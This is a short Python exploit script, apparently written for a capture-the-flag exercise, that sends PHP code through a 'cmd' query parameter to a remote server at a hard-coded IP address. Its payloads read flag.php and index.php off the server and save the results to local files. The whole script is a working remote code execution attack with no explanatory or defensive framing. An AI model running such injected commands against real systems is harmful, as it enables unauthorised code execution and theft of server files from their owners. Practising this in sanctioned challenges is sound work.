import urllib.request, urllib.parse, hashlib
T="http://211.103.180.146:34520/"
def run(v,label):
    url=T+"?cmd="+urllib.parse.quote(v, safe="")
    try:
        b=urllib.request.urlopen(url, timeout=25).read()
    except Exception as e:
        print(f"[{label}] ERR {e}"); return b""
    tail=b.split(b"?>")[-1]
    print(f"[{label}] bytes={len(tail)}\n   OUT> "+tail[:700].decode('utf-8','replace').replace("\r\n"," | ")[:700])
    return tail

run("chdir('.')?>x","chdir to docroot")
t=run("print(file_get_contents(glob('fl*')[0]))?>x","flag.php CONTENT")
open(r"D:\AI\dsh\dsh-ctf-mode\kb\tmp-eval\flagphp_dump.txt","wb").write(t)
print("   sha256(flag.php dump):", hashlib.sha256(t).hexdigest())
t2=run("print(file_get_contents(glob('i*')[0]))?>x","index.php CONTENT (first 700B)")
open(r"D:\AI\dsh\dsh-ctf-mode\kb\tmp-eval\indexphp_head.txt","wb").write(t2)
